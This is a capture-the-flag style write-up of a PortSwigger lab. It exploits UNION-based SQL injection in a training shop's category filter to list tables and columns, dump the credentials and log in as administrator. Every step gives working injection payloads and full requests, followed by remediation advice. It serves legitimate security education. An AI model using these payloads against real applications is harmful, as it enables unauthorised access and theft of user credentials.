# PortSwigger Lab: SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases

|Field|Details|
|---|---|
|**Category**|SQL Injection|
|**Difficulty**|Practitioner|
|**Tools**|Burp Suite (Proxy, Repeater)|
|**Objective**|Use a UNION attack to enumerate the database schema and retrieve credentials, then log in as `administrator`|
|**Identified Username**|`administrator`|

---

## Overview

The product category filter is vulnerable to SQL injection, and the results of the underlying query are reflected back in the application's response. This means a UNION-based attack can be used not only to confirm the injection, but to pull arbitrary data out of the database and display it directly on the page.

Because the database type is non-Oracle (Oracle requires a `FROM dual` clause for queries with no table), the standard `information_schema` views can be queried directly to enumerate tables and columns without needing to guess table names.

The attack has five steps:

1. **Confirm the injection point:** Intercept the request that sets the `category` parameter.
2. **Determine column count and types:** Find out how many columns the query returns and which of them accept text.
3. **Enumerate tables:** Query `information_schema.tables` to find the table holding credentials.
4. **Enumerate columns:** Query `information_schema.columns` to find the username and password columns.
5. **Dump credentials and log in:** Retrieve the `administrator` password and authenticate.

---

## Step 1: Identify the Injection Point

1. With Burp running, browse the shop and click a product category.
2. In **Proxy > HTTP history**, locate the request that sets the `category` parameter, for example:

```http
GET /filter?category=Gifts HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

3. Send this request to **Repeater**.

> **Screenshot 1:** Request sent to Repeater with the `category` parameter highlighted
> 
> ![](screenshots/Pasted%20image%2020261227170755.png)

---

## Step 2: Determine the Number and Type of Columns

1. Confirm the number of columns returned by the query using an incrementing `ORDER BY` payload until an error is returned, or jump straight to a `UNION SELECT` test.
2. Submit the following payload in the `category` parameter to test for two text-compatible columns:

```
'+UNION+SELECT+'abc','def'--
```

Full request:

```http
GET /filter?category=Gifts'+UNION+SELECT+'abc','def'--HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

3. The response renders without an error and displays `abc` and `def` as product entries, confirming the query returns exactly two columns and both accept string data.

> **Screenshot 2:** Response showing `abc` and `def` rendered as product listing entries

![](screenshots/Pasted%20image%2020261227170935.png)

---

## Step 3: Enumerate the Database Tables

Use `information_schema.tables` to list every table name in the database:

```
'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--
```

Full request:

```http
GET /filter?category=Gifts'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

The response lists every table in the database. Scan the output for a table name that suggests user credentials, such as `users_<random-suffix>`.

> **Screenshot 3:** Response listing table names, with the credentials table highlighted

![](screenshots/Pasted%20image%2020261227175212.png)

**Identified table:** `users_bzcycv`

---

## Step 4: Enumerate the Table's Columns

Query `information_schema.columns`, filtering on the table name found above, to list its columns:

```
'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_<random-suffix>'--
```

Full request:

```http
GET /filter?category=Gifts'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_<random-suffix>'--HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

The response lists the column names for that table, including a username-style column and a password-style column, for example `username_<random-suffix>` and `password_<random-suffix>`.

> **Screenshot 4:** Response listing column names for the credentials table

![](screenshots/Pasted%20image%2020261227175501.png)

**Identified columns:** `username_pbiirz`, `password_khsipl`

---

## Step 5: Dump the Credentials and Log In

1. Use the table and column names identified above to retrieve every username and password:

```
'+UNION+SELECT+username_<random-suffix>,+password_<random-suffix>+FROM+users_<random-suffix>--
```

Full request:

```http
GET /filter?category=Gifts'+UNION+SELECT+username_<random-suffix>,+password_<random-suffix>+FROM+users_<random-suffix>--HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

2. The response displays every account's username and password, including `administrator`.

> **Screenshot 5:** Response listing all usernames and passwords, with `administrator`'s row highlighted

![](screenshots/Pasted%20image%2020261227175938.png)

**Identified password:** `igc0dgm5f2earluc19mj`

3. Go to the login page and authenticate as `administrator` with the recovered password.
4. Confirm the lab is marked as solved.

> **Screenshot 6:** Successful login as `administrator` and lab solved banner

![](screenshots/Pasted%20image%2020261227180134.png)

---

## Key Takeaways

- When query results are reflected in the response, a UNION attack can be used to read arbitrary data, not just confirm the injection.
- Confirming the column count and which columns accept string data is a prerequisite for every later UNION payload.
- `information_schema.tables` and `information_schema.columns` let an attacker map the entire schema on non-Oracle databases without any prior knowledge of table or column names.
- Comment sequences like `--` (with a trailing space, encoded here as `--` followed by nothing since the lab strips it, or `-- -` on some databases) neutralize the rest of the original query so injected UNION clauses execute cleanly.

---

## Remediation

- Use parameterized queries (prepared statements) for all database access; never concatenate user input into SQL strings.
- Apply the principle of least privilege to the database account used by the application, restricting access to `information_schema` and other tables it does not need.
- Store passwords only as salted hashes, so that even a full dump of the credentials table does not yield usable plaintext passwords.
- Use a web application firewall and input validation as defense-in-depth, but do not rely on them as the primary control.

---

## References

- [PortSwigger: SQL injection attack, listing the database contents on non-Oracle databases](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)
- [PortSwigger: SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [PortSwigger: Examining the database in SQL injection attacks](https://portswigger.net/web-security/sql-injection/examining-the-database)
- [OWASP: SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)